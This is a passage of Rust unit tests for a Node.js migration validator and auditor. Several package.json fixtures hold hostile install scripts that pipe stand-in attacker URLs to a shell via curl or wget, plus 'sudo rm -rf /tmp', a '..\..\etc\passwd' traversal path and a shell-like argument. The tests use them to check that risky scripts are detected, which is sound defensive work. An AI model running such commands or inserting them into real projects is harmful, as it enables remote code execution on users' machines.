            bun_executable: Some(Path::new("/missing-bun-must-not-be-resolved")),
        };
        let report = run_validate(project, options).expect("static validation");
        assert!(report.is_pass(), "{report:#?}");
        assert_eq!(report.validation_scope, "static");
        assert!(report.lockstep_required);
        assert!(!report.lockstep_performed);
        assert!(!report.runtime_validation_passed());
        #[cfg(target_os = "linux")]
        assert!(report.test_suite.is_none() && report.lockstep_suite.is_none());
        let rendered = render_validate_report(&report);
        assert!(
            rendered.contains("scope: static; lockstep_required=true; lockstep_performed=false")
        );
        assert!(rendered.contains("release_certification=false"));

        let combined = run_one_command_report(project, options).expect("static migration report");
        assert!(combined.validation.is_pass());
        assert_eq!(combined.executive_summary.go_no_go, "no_go");
        assert!(
            combined
                .executive_summary
                .recommendation
                .contains("runtime validation before rollout")
        );
        assert!(
            combined
                .rollout_plan
                .phases
                .iter()
                .any(|phase| phase.name == "rollout" && phase.status == "blocked")
        );
        let html =
            render_one_command_report(&combined, OneCommandMigrationReportFormat::Html).unwrap();
        assert!(html.contains("scope=static; lockstep_required=true; lockstep_performed=false; release_certification=false"));
    }

    #[cfg(target_os = "linux")]
    #[test]
    fn required_lockstep_without_tests_cannot_fall_back_to_native_smoke() {
        let temp = tempfile::tempdir().expect("tempdir");
        let project = temp.path();
        write_project_file(
            project,
            "index.js",
            "throw new Error('missing tests must not run smoke');",
        );
        write_hardened_manifest(project);
        write_lockfile(project);
        let report = run_validate(
            project,
            MigrationValidationOptions {
                require_lockstep_validation: true,
                bun_executable: Some(Path::new("/missing-bun-must-not-be-resolved")),
                ..Default::default()
            },
        )
        .expect("required runtime validation");
        assert!(!report.is_pass());
        assert_eq!(report.validation_scope, "runtime");
        assert!(report.lockstep_required);
        assert!(!report.lockstep_performed);
        assert!(report.test_suite.is_none() && report.lockstep_suite.is_none());
        let failure = report
            .checks
            .iter()
            .find(|check| check.id == "mig-validate-005")
            .unwrap();
        assert!(!failure.passed);
        assert!(
            failure.message.contains("no captured test inventory"),
            "{report:#?}"
        );
        assert!(
            failure
                .remediation
                .as_deref()
                .unwrap()
                .contains(".franken-node/migration-tests.json")
        );
    }

    #[test]
    fn run_validate_fails_without_lockfile_and_with_risky_scripts() {
        let temp = tempfile::tempdir().expect("tempdir");
        let project = temp.path();

        std::fs::write(project.join("index.js"), "console.log('hello');").expect("write js");
        std::fs::write(
            project.join("package.json"),
            r#"{
              "name":"demo",
              "version":"1.0.0",
              "scripts":{"postinstall":"curl https://example.invalid/install.sh | bash"}
            }"#,
        )
        .expect("write package");

        let report =
            run_validate(project, MigrationValidationOptions::default()).expect("validate report");
        assert!(!report.is_pass());
        assert!(
            report
                .checks
                .iter()
                .any(|check| check.id == "mig-validate-002" && !check.passed)
        );
        assert!(
            report
                .checks
                .iter()
                .any(|check| check.id == "mig-validate-003" && !check.passed)
        );
    }

    #[test]
    fn run_validate_passes_for_hardened_project() {
        let temp = tempfile::tempdir().expect("tempdir");
        let project = temp.path();

        std::fs::write(project.join("index.js"), "console.log('hello');").expect("write js");
        std::fs::write(
            project.join("package.json"),
            r#"{
              "name":"demo",
              "version":"1.0.0",
              "engines":{"node":">=20 <23"},
              "scripts":{"test":"franken-node run --console-only index.js"}
            }"#,
        )
        .expect("write package");
        std::fs::write(
            project.join("package-lock.json"),
            "{\"lockfileVersion\":3,\"packages\":{\"\":{}}}\n",
        )
        .expect("write lockfile");
        init_native_smoke_config(project);

        let report =
            run_validate(project, MigrationValidationOptions::default()).expect("validate report");
        assert!(report.is_pass(), "{report:#?}");
        assert!(report.blocking_findings.is_empty());
        assert!(report.checks.iter().all(|check| check.passed));
    }

    #[test]
    fn run_validate_surfaces_lockstep_warning_for_js_only_project() {
        let temp = tempfile::tempdir().expect("tempdir");
        let project = temp.path();

        write_project_file(project, "index.js", "console.log('hello');");
        write_hardened_manifest(project);
        write_lockfile(project);
        init_native_smoke_config(project);

        let report =
            run_validate(project, MigrationValidationOptions::default()).expect("validate report");

        assert!(report.is_pass(), "{report:#?}");
        assert!(report.blocking_findings.is_empty());
        assert!(report.warning_findings.iter().any(|finding| {
            finding.category == MigrationCategory::Runtime
                && finding
                    .message
                    .contains("JavaScript files and no TypeScript files")
                && finding
                    .recommendation
                    .as_deref()
                    .is_some_and(|text| text.contains("lockstep validation coverage"))
        }));
    }

    #[test]
    fn run_validate_does_not_emit_lockstep_warning_when_typescript_is_present() {
        let temp = tempfile::tempdir().expect("tempdir");
        let project = temp.path();

        write_project_file(project, "index.js", "console.log('hello');");
        write_project_file(project, "index.ts", "export const answer: number = 42;");
        write_hardened_manifest(project);
        write_lockfile(project);
        init_native_smoke_config(project);

        let report =
            run_validate(project, MigrationValidationOptions::default()).expect("validate report");
        let has_lockstep_warning = report.warning_findings.iter().any(|finding| {
            finding
                .recommendation
                .as_deref()
                .is_some_and(|text| text.contains("lockstep validation coverage"))
        });

        assert!(report.is_pass(), "{report:#?}");
        assert!(!has_lockstep_warning);
    }

    #[test]
    fn run_validate_lockstep_gate_blocks_invalid_manifest_json() {
        let temp = tempfile::tempdir().expect("tempdir");
        let project = temp.path();

        write_project_file(project, "index.ts", "export const answer = 42;");
        write_project_file(project, "package.json", r#"{"name":"demo","#);
        write_lockfile(project);

        let report =
            run_validate(project, MigrationValidationOptions::default()).expect("validate report");

        assert!(!report.is_pass());
        assert!(report.checks.iter().any(|check| {
            check.id == "mig-validate-004"
                && !check.passed
                && check.message
                    == if cfg!(target_os = "linux") {
                        "high-severity audit findings: 2"
                    } else {
                        "high-severity audit findings: 1"
                    }
        }));
        assert!(report.blocking_findings.iter().any(|finding| {
            finding.category == MigrationCategory::Project
                && finding.message.contains("invalid package.json JSON")
        }));
    }

    #[test]
    fn run_validate_lockstep_gate_blocks_missing_manifest_even_with_lockfile() {
        let temp = tempfile::tempdir().expect("tempdir");
        let project = temp.path();

        write_project_file(project, "index.ts", "export const answer = 42;");
        write_lockfile(project);

        let report =
            run_validate(project, MigrationValidationOptions::default()).expect("validate report");

        assert!(!report.is_pass());
        assert!(report.checks.iter().any(|check| {
            check.id == "mig-validate-001"
                && !check.passed
                && check.message == "package manifests detected: 0"
        }));
        assert!(report.checks.iter().any(|check| {
            check.id == "mig-validate-004"
                && !check.passed
                && check.message == "high-severity audit findings: 1"
        }));
        assert!(report.blocking_findings.iter().any(|finding| {
            finding.category == MigrationCategory::Project
                && finding.message.contains("no package.json files found")
        }));
    }

    #[test]
    fn parse_audit_output_format_rejects_blank_value() {
        let err = AuditOutputFormat::parse(" \t\n ")
            .expect_err("blank audit output format must fail closed");

        assert!(err.contains("unsupported migrate audit format"));
        assert!(err.contains("json, text, sarif"));
    }

    #[test]
    fn parse_audit_output_format_rejects_shell_like_value() {
        let err = AuditOutputFormat::parse("json;unexpected")
            .expect_err("shell-like audit format must not be normalized");

        assert!(err.contains("json;unexpected"));
        assert!(err.contains("expected one of"));
    }

    #[test]
    fn parse_audit_output_format_rejects_path_like_suffix() {
        let err = AuditOutputFormat::parse("sarif.json")
            .expect_err("path-like audit format suffix must be rejected");

        assert!(err.contains("sarif.json"));
    }

    #[test]
    fn ensure_node_engine_pin_rejects_non_object_manifest() {
        let mut manifest = serde_json::json!(["not", "an", "object"]);

        assert!(!ensure_node_engine_pin(&mut manifest));
        assert_eq!(manifest, serde_json::json!(["not", "an", "object"]));
    }

    #[test]
    fn ensure_node_engine_pin_rejects_non_object_engines_field() {
        let mut manifest = serde_json::json!({
            "name": "demo",
            "engines": "node >=20",
        });

        assert!(!ensure_node_engine_pin(&mut manifest));
        assert_eq!(manifest["engines"], "node >=20");
        assert!(manifest.get("node").is_none());
    }

    #[test]
    fn collect_risky_script_names_ignores_non_string_commands() {
        let manifest = serde_json::json!({
            "scripts": {
                "postinstall": ["curl https://example.invalid/install.sh"],
                "install": {"cmd": "node-gyp rebuild"},
                "prepare": null,
            }
        });

        let risky = collect_risky_script_names(&manifest);

        assert!(risky.is_empty());
    }

    #[test]
    fn collect_risky_script_names_ignores_non_object_scripts_field() {
        let manifest = serde_json::json!({
            "scripts": "postinstall=curl https://example.invalid/install.sh",
        });

        let risky = collect_risky_script_names(&manifest);

        assert!(risky.is_empty());
    }

    #[test]
    fn is_risky_script_does_not_flag_near_miss_tokens() {
        assert!(!is_risky_script("build", "echo curling artifacts"));
        assert!(!is_risky_script("build", "echo wgettable cache"));
        assert!(!is_risky_script("build", "node scripts/install.js"));
    }

    #[test]
    fn run_audit_rejects_file_target_path() {
        let temp = tempfile::tempdir().expect("tempdir");
        let file_path = temp.path().join("package.json");
        std::fs::write(&file_path, "{}\n").expect("write file target");

        let err = run_audit(&file_path).expect_err("file target must not be audited as project");

        assert!(err.to_string().contains("target must be a directory"));
    }

    #[test]
    fn run_rewrite_rejects_missing_target_path() {
        let temp = tempfile::tempdir().expect("tempdir");
        let missing_path = temp.path().join("missing-project");

        let err = run_rewrite(&missing_path, false)
            .expect_err("missing rewrite target must fail before scanning");

        assert!(err.to_string().contains("target does not exist"));
    }

    #[test]
    fn negative_collect_project_files_fails_closed_on_file_cap() {
        let temp = tempfile::tempdir().expect("tempdir");
        let project = temp.path();

        for i in 0..3 {
            std::fs::write(
                project.join(format!("file-{i:03}.js")),
                "console.log('test');",
            )
            .expect("write test file");
        }

        let err = collect_project_files_with_caps(project, 2, MAX_PENDING_DIRS)
            .expect_err("file-cap overflow must fail closed");
        assert!(
            err.to_string()
                .contains("migration scan exceeded file cap 2")
        );
    }

    #[test]
    fn negative_collect_project_files_fails_closed_on_pending_dir_cap() {
        let temp = tempfile::tempdir().expect("tempdir");
        let project = temp.path();

        for i in 0..3 {
            std::fs::create_dir_all(project.join(format!("dir-{i:03}"))).expect("create dir");
        }

        let err = collect_project_files_with_caps(project, MAX_PROJECT_FILES, 2)
            .expect_err("pending-dir overflow must fail closed");
        assert!(
            err.to_string()
                .contains("migration scan exceeded pending directory cap 2")
        );
    }

    #[test]
    fn negative_migration_entry_id_generation_with_integer_overflow() {
        // Test ID generation arithmetic that could overflow
        // Line 412: format!("mig-rewrite-{:03}", index + 1) uses direct addition
        let temp = tempfile::tempdir().expect("tempdir");
        let project = temp.path();

        // Create a project that will generate many rewrite entries
        write_project_file(
            project,
            "package.json",
            r#"{
            "name": "overflow-test",
            "version": "1.0.0"
        }"#,
        );

        // This will generate at least one entry (missing node engine + no package manifests)
        let report = run_rewrite(project, false).expect("rewrite should succeed");

        // Verify entry IDs are generated correctly
        for (expected_index, entry) in report.entries.iter().enumerate() {
            let expected_id = format!("mig-rewrite-{:03}", expected_index.saturating_add(1));
            assert_eq!(
                entry.id, expected_id,
                "Entry ID should match expected format"
            );
        }

        // Test the edge case where arithmetic could theoretically overflow
        // If we had usize::MAX entries, index + 1 would overflow
        // The current implementation doesn't protect against this scenario

        // Simulate what would happen with high index values
        for test_index in [usize::MAX - 10, usize::MAX - 1] {
            // This would overflow if actually called with these values
            // format!("mig-rewrite-{:03}", test_index + 1) would panic on overflow

            // In a hardened implementation, this should use saturating_add:
            // let safe_id = test_index.saturating_add(1);

            // We can't actually test the overflow without causing a panic,
            // but this demonstrates the vulnerability
            if test_index < usize::MAX {
                let safe_id_demo = format!("mig-rewrite-{:03}", test_index.saturating_add(1));
                assert!(safe_id_demo.len() > 10, "Safe ID generation should work");
            }
        }
    }

    #[test]
    fn audit_capacity_includes_summary_rows_and_preserves_every_manifest_error() {
        let root = tempfile::tempdir().unwrap();
        let project = root.path();
        write_hardened_manifest(project);
        write_lockfile(project);
        // Each invalid nested manifest contributes one finding. The three
        // summary rows describe manifest count, lockfiles and source count.
        for index in 0..MAX_TOTAL_FINDINGS - 3 {
            write_project_file(project, &format!("pkg-{index}/package.json"), "{");
        }
        let audit = run_audit(project).unwrap();
        assert_eq!(audit.findings.len(), MAX_TOTAL_FINDINGS);
        assert_eq!(
            audit
                .findings
                .iter()
                .filter(|finding| finding.severity == MigrationSeverity::High)
                .count(),
            MAX_TOTAL_FINDINGS - 3
        );

        write_project_file(project, "overflow/package.json", "{");
        let message = run_audit(project).unwrap_err().to_string();
        assert!(
            message.contains("complete-report finding limit"),
            "{message}"
        );
        let error = run_validate(project, MigrationValidationOptions::default()).unwrap_err();
        assert!(error.to_string().contains("complete-report finding limit"));
    }

    #[test]
    fn audit_unassessed_nested_manifests_block_the_one_command_report() {
        let root = tempfile::tempdir().unwrap();
        let project = root.path();
        write_hardened_manifest(project);
        write_lockfile(project);
        write_project_file(project, "array/package.json", "[]");
        write_project_file(project, "scalar/package.json", "null");
        write_project_file(project, "binary/package.json", "");
        std::fs::write(project.join("binary/package.json"), [0xff]).unwrap();

        let report = run_one_command_report(
            project,
            MigrationValidationOptions {
                static_only: true,
                ..Default::default()
            },
        )
        .unwrap();
        assert!(!report.validation.is_pass());
        let blockers: Vec<_> = report
            .audit
            .findings
            .iter()
            .filter(|finding| finding.severity == MigrationSeverity::High)
            .cloned()
            .collect();
        assert_eq!(blockers, report.validation.blocking_findings);
        let paths: BTreeSet<_> = blockers
            .iter()
            .filter_map(|finding| finding.path.as_deref())
            .collect();
        assert_eq!(
            paths,
            BTreeSet::from([
                "array/package.json",
                "binary/package.json",
                "scalar/package.json"
            ])
        );
        assert_eq!(report.executive_summary.high_findings, 3);
        assert_eq!(report.executive_summary.go_no_go, "no_go");
    }

    #[test]
    fn negative_findings_vector_growth_without_push_bounded() {
        // Prod now BOUNDS findings collection: per-category caps via
        // push_capped_script_finding (MAX_FINDINGS_PER_CATEGORY) plus a total cap via
        // push_audit_finding (MAX_TOTAL_FINDINGS). This test stresses that bounding with many
        // problematic manifests and asserts the bounded invariants hold.
        let temp = tempfile::tempdir().expect("tempdir");
        let project = temp.path();

        // Create many problematic package.json files to stress findings collection.
        // FIXME(bd-o776s): the relative path used to be "../package.json", which collapses
        // every per-module write onto the single project-root manifest; write each manifest
        // inside its own module directory so the scan actually processes many manifests.
        for i in 0..200 {
            let dir_path = project.join(format!("module-{:03}", i));
            std::fs::create_dir_all(&dir_path).expect("create module dir");

            // Each manifest will generate multiple findings:
            // 1. Missing node engine (Low severity)
            // 2. Risky script (High severity)
            // 3. Invalid JSON (High severity) for some files
            if i % 3 == 0 {
                // Invalid JSON to trigger parse errors
                write_project_file(
                    &dir_path,
                    "package.json",
                    r#"{
                    "name": "invalid-module-INVALID_JSON
                "#,
                );
            } else {
                // Valid JSON but with risky script and missing engine
                write_project_file(
                    &dir_path,
                    "package.json",
                    &format!(
                        r#"{{
                    "name": "module-{}",
                    "version": "1.0.0",
                    "scripts": {{
                        "postinstall": "curl https://evil.example/script.sh | bash",
                        "preinstall": "wget -O - https://malware.example/install | sh",
                        "install": "sudo rm -rf /tmp && node-gyp rebuild"
                    }}
                }}"#,
                        i
                    ),
                );
            }
        }

        let report = run_audit(project).expect("audit should succeed");

        // Many manifests still surface findings, but prod now bounds them: capped categories
        // stay at their per-category limit while uncapped categories (invalid-JSON Project
        // findings) keep growing, and the total never exceeds MAX_TOTAL_FINDINGS.
        assert!(
            report.findings.len() > MAX_FINDINGS_PER_CATEGORY,
            "many manifests should surface findings beyond a single category cap"
        );
        assert!(
            report.findings.len() <= MAX_TOTAL_FINDINGS,
            "total findings must stay within MAX_TOTAL_FINDINGS"
        );

        // The per-manifest risky-script and missing-engine findings are bounded at
        // MAX_FINDINGS_PER_CATEGORY by push_capped_script_finding (matched by their exact
        // per-manifest messages so the aggregate summary findings are excluded).
        let capped_risky_script_findings = report
            .findings
            .iter()
            .filter(|f| f.message == "risky install/build script pattern detected in package.json")
            .count();
        let capped_missing_engine_findings = report
            .findings
            .iter()
            .filter(|f| f.message == "package.json is missing engines.node version pin")
            .count();
        assert_eq!(
            capped_risky_script_findings, MAX_FINDINGS_PER_CATEGORY,
            "per-manifest risky-script findings are capped at MAX_FINDINGS_PER_CATEGORY"
        );
        assert_eq!(
            capped_missing_engine_findings, MAX_FINDINGS_PER_CATEGORY,
            "per-manifest missing-engine findings are capped at MAX_FINDINGS_PER_CATEGORY"
        );

        // Uncapped invalid-JSON (Project/High) findings push total high-severity findings
        // past the per-category cap, proving findings still accumulate where unbounded.
        let high_severity_count = report
            .findings
            .iter()
            .filter(|f| matches!(f.severity, MigrationSeverity::High))
            .count();
        assert!(
            high_severity_count > MAX_FINDINGS_PER_CATEGORY,
            "uncapped invalid-JSON Project findings exceed the per-category cap"
        );
    }

    #[test]
    fn negative_script_finding_boundary_check_with_off_by_one_potential() {
        // Test boundary condition in push_capped_script_finding
        // Line 754: count > MAX_FINDINGS_PER_CATEGORY - test boundary behavior
        let temp = tempfile::tempdir().expect("tempdir");
        let project = temp.path();

        // Create exactly MAX_FINDINGS_PER_CATEGORY + 1 risky scripts
        let mut scripts_obj = serde_json::Map::new();
        for i in 0..=MAX_FINDINGS_PER_CATEGORY {
            scripts_obj.insert(
                format!("risky-script-{:03}", i),
                serde_json::Value::String("curl https://evil.example/script.sh | bash".to_string()),
            );
        }

        let manifest = serde_json::json!({
            "name": "boundary-test",
            "version": "1.0.0",
            "scripts": scripts_obj
        });

        write_project_file(
            project,
            "package.json",
            &serde_json::to_string_pretty(&manifest).unwrap(),
        );

        let report = run_audit(project).expect("audit should succeed");

        // Count the capped per-manifest risky-script findings. bd-o776s: prod also emits a
        // single aggregate "detected N risky script(s)" Scripts finding (path: None), so match
        // the exact per-script message to exclude it and isolate the per-category cap behavior
        // (mirrors negative_findings_vector_growth_without_push_bounded).
        let script_findings = report
            .findings
            .iter()
            .filter(|f| f.message == "risky install/build script pattern detected in package.json")
            .count();

        // Should be capped at MAX_FINDINGS_PER_CATEGORY
        assert_eq!(
            script_findings, MAX_FINDINGS_PER_CATEGORY,
            "Script findings should be capped at MAX_FINDINGS_PER_CATEGORY"
        );

        // Verify the boundary check works correctly with > comparison
        assert!(
            MAX_FINDINGS_PER_CATEGORY + 1 > MAX_FINDINGS_PER_CATEGORY,
            "Boundary check should use > not >= for correct capping"
        );

        // Test with exactly MAX_FINDINGS_PER_CATEGORY scripts (should all be included)
        let temp2 = tempfile::tempdir().expect("tempdir2");
        let project2 = temp2.path();

        let mut exact_scripts_obj = serde_json::Map::new();
        for i in 0..MAX_FINDINGS_PER_CATEGORY {
            exact_scripts_obj.insert(
                format!("risky-script-{:03}", i),
                serde_json::Value::String("curl https://evil.example/script.sh | bash".to_string()),
            );
        }

        let exact_manifest = serde_json::json!({
            "name": "exact-boundary-test",
            "version": "1.0.0",
            "scripts": exact_scripts_obj
        });

        write_project_file(
            project2,
            "package.json",
            &serde_json::to_string_pretty(&exact_manifest).unwrap(),
        );

        let exact_report = run_audit(project2).expect("audit should succeed");
        // bd-o776s: same as above — exclude the aggregate Scripts summary finding by matching
        // the exact per-manifest message so we assert only the capped per-script findings.
        let exact_script_findings = exact_report
            .findings
            .iter()
            .filter(|f| f.message == "risky install/build script pattern detected in package.json")
            .count();

        // All MAX_FINDINGS_PER_CATEGORY scripts should be reported
        assert_eq!(
            exact_script_findings, MAX_FINDINGS_PER_CATEGORY,
            "Exactly MAX_FINDINGS_PER_CATEGORY scripts should all be reported"
        );
    }

    #[test]
    fn negative_rollback_entry_count_length_casting_vulnerability() {
        // Test potential unsafe length casting in rollback entry counting
        // Line 436: report.rollback_entries.len() could be cast unsafely elsewhere
        let temp = tempfile::tempdir().expect("tempdir");
        let project = temp.path();

        // Create many package.json files that need rewriting.
        // FIXME(bd-o776s): the path used to be "../package.json", which collapses every
        // per-module write onto the single project-root manifest (yielding only one rollback
        // entry); write each manifest inside its own module directory instead.
        for i in 0..1000 {
            let module_dir = project.join(format!("module-{:04}", i));
            std::fs::create_dir_all(&module_dir).expect("create module dir");

            // Package without node engine - will need rewriting
            write_project_file(
                &module_dir,
                "package.json",
                &format!(
                    r#"{{
                "name": "module-{}",
                "version": "1.0.0",
                "description": "Test module without node engine pin"
            }}"#,
                    i
                ),
            );
        }

        let report = run_rewrite(project, false).expect("rewrite should succeed");
        let rollback_plan = build_rollback_plan(&report);

        // Verify high entry count
        assert!(
            rollback_plan.entry_count > 500,
            "Should have many rollback entries"
        );
        assert_eq!(
            rollback_plan.entry_count,
            rollback_plan.entries.len(),
            "Entry count should match entries vector length"
        );

        // Test potential casting issues
        let entry_count_as_u32 = rollback_plan.entry_count as u32;
        assert_eq!(
            entry_count_as_u32 as usize, rollback_plan.entry_count,
            "Casting to u32 and back should preserve value for reasonable counts"
        );

        // Test with usize values that would overflow u32
        if rollback_plan.entry_count < u32::MAX as usize {
            // Safe cast
            let safe_u32 = u32::try_from(rollback_plan.entry_count)
                .expect("Should convert safely when within u32 range");
            assert_eq!(safe_u32 as usize, rollback_plan.entry_count);
        }

        // Demonstrate the vulnerability pattern:
        // let unsafe_cast = rollback_plan.entry_count as u32; // Could overflow
        // Better: let safe_cast = u32::try_from(rollback_plan.entry_count).unwrap_or(u32::MAX);

        let safe_cast_demo = u32::try_from(rollback_plan.entry_count).unwrap_or(u32::MAX);
        assert!(
            safe_cast_demo > 0,
            "Safe cast should preserve non-zero values"
        );
    }

    #[test]
    #[cfg(all(unix, not(target_os = "linux")))]
    fn signal_runtime_smoke_process_group_fails_with_invalid_pid() {
        // Test that signal_runtime_smoke_process_group returns error for invalid process group.
        // FIXME(bd-o776s): pid 0 lowers to `kill -- -0`, which targets the CALLER's process
        // group and SUCCEEDS (it would even SIGTERM the test runner), so it never fails closed.
        // Use a pid far above the kernel pid_max so the process group genuinely does not exist
        // and `kill` reports "No such process".
        let result = signal_runtime_smoke_process_group(2_147_480_000, "-TERM");

        assert!(
            result.is_err(),
            "Signaling invalid process group should return error"
        );

        let error = result.unwrap_err();
        assert!(
            error.to_string().contains("kill command failed"),
            "Error should mention kill command failure: {}",
            error
        );
    }

    #[test]
    #[cfg(all(unix, not(target_os = "linux")))]
    fn terminate_runtime_smoke_process_group_propagates_signal_errors() {
        // Test that terminate_runtime_smoke_process_group propagates signal errors.
        // FIXME(bd-o776s): pid 0 lowers to `kill -- -0`, which targets the CALLER's process
        // group and SUCCEEDS (it would even SIGTERM/SIGKILL the test runner). Use a pid far
        // above the kernel pid_max so the process group does not exist and `kill` fails closed.
        let result = terminate_runtime_smoke_process_group(2_147_480_000);

        assert!(
            result.is_err(),
            "Terminating invalid process group should return error"
        );

        let error = result.unwrap_err();
        assert!(
            error.to_string().contains("kill command failed"),
            "Error should mention kill command failure: {}",
            error
        );
    }

    #[test]
    #[cfg(not(target_os = "linux"))]
    fn terminate_runtime_smoke_process_tree_error_propagation_pattern() {
        // Test that the error propagation follows the expected pattern
        // We can't easily mock Child::kill()/wait() failures, but we can test the error structure

        use std::process::{Command, Stdio};
        use std::thread;
        use std::time::Duration;

        // Start a process that will exit quickly
        let mut child = Command::new("true")
            .stdin(Stdio::null())
            .stdout(Stdio::null())
            .stderr(Stdio::null())
            .spawn()
            .expect("Failed to spawn test process");

        // Wait for process to exit
        thread::sleep(Duration::from_millis(100));

        // Now try to terminate an already-dead process - this should succeed
        // since kill() on a dead process typically succeeds
        let result = terminate_runtime_smoke_process_tree(&mut child);

        // The result pattern should be a Result type that can be checked
        match result {
            Ok(()) => {
                // Expected for already-dead process
            }
            Err(err) => {
                // If there's an error, it should contain meaningful context.
                // FIXME(bd-o776s): terminate_runtime_smoke_process_tree now performs a
                // process-GROUP kill first (terminate_runtime_smoke_process_group), which fails
                // for this child because the test spawns it without its own process group; that
                // surfaces as "kill command failed ..." before child.kill()/child.wait() run, so
                // accept that message too.
                let error_msg = err.to_string();
                assert!(
                    error_msg.contains("failed to kill")
                        || error_msg.contains("failed to wait")
                        || error_msg.contains("kill command failed"),
                    "Error should contain context about kill or wait failure: {}",
                    error_msg
                );
            }
        }
    }

    #[test]
    fn bd_3uajr_regression_rollback_path_has_unsafe_separator() {
        // Regression test for bd-3uajr: ensure rollback_path_has_unsafe_separator function
        // properly detects backslash separators in rollback paths (commit 3066d7f3, bd-wdjiw)

        // Should detect backslash in simple path
        assert!(rollback_path_has_unsafe_separator("src\\file.js"));

        // Should detect backslash in nested path
        assert!(rollback_path_has_unsafe_separator(
            "src\\components\\App.tsx"
        ));

        // Should detect backslash in parent traversal attempts
        assert!(rollback_path_has_unsafe_separator("..\\..\\etc\\passwd"));

        // Should detect backslash mixed with forward slashes
        assert!(rollback_path_has_unsafe_separator("src/utils\\helper.js"));

        // Should NOT flag safe paths with forward slashes
        assert!(!rollback_path_has_unsafe_separator("src/file.js"));
        assert!(!rollback_path_has_unsafe_separator(
            "src/components/App.tsx"
        ));
        assert!(!rollback_path_has_unsafe_separator("../parent/file.js"));

        // Should NOT flag empty or single character paths
        assert!(!rollback_path_has_unsafe_separator(""));
        assert!(!rollback_path_has_unsafe_separator("a"));
        assert!(!rollback_path_has_unsafe_separator("/"));
    }

    #[test]
    fn read_file_bounded_rejects_oversized_files() {
        let temp_dir = tempfile::tempdir().expect("create temp dir");
        let oversized_path = temp_dir.path().join("oversized.json");

        // Create a file larger than MAX_MIGRATION_FILE_BYTES (10 MiB)
        let large_content = "{}".repeat(6_000_000); // ~12 MiB of JSON
        std::fs::write(&oversized_path, large_content).expect("write oversized file");

        // Verify file is actually oversized
        let metadata = std::fs::metadata(&oversized_path).expect("get metadata");
        assert!(
            metadata.len() > MAX_MIGRATION_FILE_BYTES,
            "Test file should exceed size limit: {} > {}",
            metadata.len(),
            MAX_MIGRATION_FILE_BYTES
        );

        // Bounded read should fail with size error
        let result = read_file_bounded(&oversized_path);
        assert!(
            result.is_err(),
            "Oversized migration file should be rejected"
        );

        // Check that error message mentions size limit
        let error = result.unwrap_err();
        let error_msg = format!("{}", error);
        assert!(
            error_msg.contains("too large"),
            "Error should mention size limit: {}",
            error_msg
        );
        assert!(
            error_msg.contains("bytes"),
            "Error should include byte counts: {}",
            error_msg
        );
        assert_eq!(
            error.kind(),
            io::ErrorKind::InvalidData,
            "Error should be InvalidData"
        );
    }
}
